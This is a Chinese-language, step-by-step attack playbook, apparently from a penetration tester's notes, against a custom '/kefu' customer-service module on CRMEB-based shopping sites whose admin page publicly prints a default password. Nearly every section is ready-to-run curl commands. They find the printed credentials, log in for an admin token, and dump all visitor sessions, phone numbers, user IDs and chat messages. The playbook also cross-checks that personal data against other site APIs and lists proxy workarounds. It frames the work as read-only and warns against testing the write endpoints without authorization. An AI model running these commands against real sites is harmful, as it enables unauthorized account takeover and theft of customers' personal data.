# 自建客服系统 /kefu 后台默认口令明印在公开前端页面 → 客服后台接管（只读）

> 适用：CRMEB 系站点常见的自研二开客服模块 `/kefu/`（访客端 chat.html + 客服端 admin.html + PHP 单体 api.php?act=）。

## 1. 发现面（无需任何凭据）

```bash
T=https://TARGET
# 两个入口都应 200
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/kefu/chat.html"
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/kefu/admin.html"

# 关键：把默认账号/口令印在页面上
curl -sk --noproxy '*' "$T/kefu/admin.html" | grep -nE '默认账号|class="tip"|id="uname"|id="upass"'
```

命中形如：

```html
<div class="tip">默认账号 kefu / 密码 ****（请在登录后及时修改）</div>
```

登录框字段为 `id=uname` / `id=upass`，提交到 `api.php?act=admin_login`（FormData）。

## 2. 匿名登录取客服令牌

```bash
curl -sk --noproxy '*' -X POST "$T/kefu/api.php?act=admin_login" \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=kefu&password=<页面所印口令>'
# => {"code":0,"msg":"ok","data":{"token":"<TOKEN>","nickname":"<客服名>"}}
```

阴性对照（必做，排除「口令通配」导致的假阳性）：

```bash
curl -sk --noproxy '*' -X POST "$T/kefu/api.php?act=admin_login" \
     -d 'username=zz_nonexist_x&password=<同口令>'
# => {"code":401,"msg":"账号或密码错误"}
```

令牌自检：

```bash
TK=<TOKEN>
curl -sk --noproxy '*' -X POST "$T/kefu/api.php?act=admin_me" -d "token=$TK"
# => {"code":0,"data":{"nickname":"...","agent_id":"2","mer_id":0}}
```

## 3. 只读取证（管理员域数据）

```bash
# 全量访客客服会话：session_id / nickname / phone / uid / status / last_msg
curl -sk --noproxy '*' "$T/kefu/api.php?act=admin_sessions&token=$TK"

# 任意会话的逐条消息
curl -sk --noproxy '*' "$T/kefu/api.php?act=admin_messages&token=$TK&session_id=<SESSION_ID>"

# 客服话术库 / 自动回复库 / 统计
curl -sk --noproxy '*' "$T/kefu/api.php?act=script_list&token=$TK"
curl -sk --noproxy '*' "$T/kefu/api.php?act=auto_list&token=$TK"
curl -sk --noproxy '*' "$T/kefu/api.php?act=admin_stats&token=$TK"
```

基线（证明数据确在登录态之后）：

```bash
curl -sk --noproxy '*' "$T/kefu/api.php?act=admin_sessions"
# => {"code":401,"msg":"未登录"}
```

## 4. 对账方法（把「通」判成「实锤」）

- 从 `admin_sessions` 里挑一条留言里提到商品/订单的会话，用 `admin_messages` 取原始消息
  （形如 `【咨询商品】<商品名> ¥<价格>`），与站点前台商品页价格/名称对上。
- 会话里的 `uid` + `phone` 与站点其它只读接口（会员/积分/股东等模块）交叉比对，逐字一致即证明是真实生产数据而非测试种子。
- `admin_stats` 的 total 应等于 `admin_sessions` 返回条数（分页时注意累加）。

## 5. 边界（务必写进报告，别夸）

- 该 token **不是** CRMEB 管理员 JWT：
  - `GET /kefu/workbench.php?token=<客服token>` → 小体积「CRMEB登录无效」页；
  - `X-Token: Bearer <客服token>` 打 `/sys/*` → `{"status":40000,"message":"token 已过期，请重新登录"}`。
- 因此影响面限于「客服后台域」：访客会话 PII、话术库、以客服身份回复/接管会话的**接口能力**。
- 写接口 `admin_reply` / `admin_takeover` / `admin_close` 会真实触达线上访客，**未获授权不得实测**，报告中只能写「具备接口能力，未验证」。

## 6. 常见失败原因

| 现象 | 判读 |
|---|---|
| admin.html 200 但无 `默认账号` 字样 | 管理员已按提示改口令；转弱口令/其它泄露面 |
| admin_login 401 | 口令已改，或该套代码默认账号名不是 kefu |
| /kefu/admin.html 404 | 无自研客服模块 |
| 空响应 / TLS EOF / 代理页 | 走了本机 HTTP 代理造成假阴性；加 `--noproxy '*'`，必要时 `--resolve 域名:443:源站IP` |
| 只能读不能写 | 正常，本条目只主张只读面 |